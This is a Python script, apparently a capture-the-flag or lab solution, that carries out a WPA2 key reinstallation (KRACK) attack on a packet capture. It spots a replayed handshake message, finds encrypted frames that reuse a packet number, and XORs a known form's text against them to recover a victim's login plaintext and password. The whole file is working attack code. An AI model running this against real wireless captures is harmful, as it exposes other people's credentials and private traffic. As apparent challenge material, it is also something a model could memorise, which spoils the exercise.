"""Key reinstallation Attack"""

from collections import defaultdict
from scapy.all import rdpcap
from scapy.layers.dot11 import Dot11, Dot11CCMP
from scapy.layers.eap import EAPOL_KEY


def xor_bytes(b1: bytes, b2: bytes) -> bytes:
    """XOR two equal-length byte sequences byte-by-byte and return the resulting bytes object."""
    return bytes(x ^ y for x, y in zip(b1, b2))


def find_target_mac(pcap) -> str:
    """Return the client MAC that received a replayed EAPOL Message 3."""
    msg3_indices = defaultdict(list)

    for idx, pkt in enumerate(pcap):
        if not (pkt.haslayer(Dot11) and pkt.haslayer(EAPOL_KEY)):
            continue

        dot11 = pkt[Dot11]
        eapol_k = pkt[EAPOL_KEY]

        if bool(dot11.FCfield.from_DS) and eapol_k.install == 1:
            msg3_indices[dot11.addr1].append(idx)

    for addr, indices in msg3_indices.items():
        if len(indices) > 1:
            return addr

    raise ValueError("No replayed Message 3 found in capture.")


def get_pn_collisions(pcap, target_mac: str) -> dict:
    """Group non-retry encrypted data frames by 48-bit PN and keep collisions."""
    frames_by_pn = defaultdict(list)

    for idx, pkt in enumerate(pcap):
        if not (pkt.haslayer(Dot11) and pkt.haslayer(Dot11CCMP)):
            continue

        dot11 = pkt[Dot11]
        if (
            dot11.type == 2
            and bool(dot11.FCfield.protected)
            and dot11.addr2 == target_mac
            and not bool(dot11.FCfield.retry)
        ):
            ccmp = pkt[Dot11CCMP]
            pn = int.from_bytes(
                bytes([ccmp.PN0, ccmp.PN1, ccmp.PN2, ccmp.PN3, ccmp.PN4, ccmp.PN5]),
                "little",
            )
            ciphertext = ccmp.data[:-8]  # Strip trailing 8-byte MIC
            frames_by_pn[pn].append((idx, ciphertext))

    return {pn: frames for pn, frames in frames_by_pn.items() if len(frames) > 1}


def select_form_pair(pn_collisions: dict, form_len: int) -> tuple[bytes, bytes]:
    """Find the colliding pair whose pre-reset frame can hold the uploaded form."""
    for frames in pn_collisions.values():
        (_, ct_form), (_, ct_login) = frames[:2]

        if len(ct_form) <= 60 or len(ct_login) <= 60:
            continue
        if len(ct_form) < form_len + 48:
            continue

        return ct_form, ct_login

    raise ValueError("No matching PN collision found for the known form length.")


def find_password(ct_form: bytes, ct_login: bytes, form_bytes: bytes, crib_len: int = 60) -> str:
    """Crib-drag the known form prefix across C1 ^ C2 to recover the login plaintext."""
    min_len = min(len(ct_form), len(ct_login))
    xor_c1_c2 = xor_bytes(ct_form[:min_len], ct_login[:min_len])
    crib = form_bytes[:crib_len]

    for offset in range(48, len(xor_c1_c2) - crib_len + 1):
        candidate = xor_bytes(xor_c1_c2[offset : offset + crib_len], crib)
        printable = sum(1 for b in candidate if 32 <= b <= 126 or b in (10, 13))

        if printable / crib_len > 0.85:
            tail_len = len(xor_c1_c2) - offset
            decrypted_tail = xor_bytes(xor_c1_c2[offset:], form_bytes[:tail_len])
            return decrypted_tail.decode("utf-8", errors="replace")

    raise ValueError("Failed to align known plaintext with XOR stream.")


def main():
    pcap = rdpcap("capture-5.pcap")
    with open("expense-form.txt", "rb") as f:
        form_bytes = f.read()

    target_mac = find_target_mac(pcap)
    collisions = get_pn_collisions(pcap, target_mac)
    ct_form, ct_login = select_form_pair(collisions, len(form_bytes))
    plaintext = find_password(ct_form, ct_login, form_bytes)

    print(plaintext)


if __name__ == "__main__":
    main()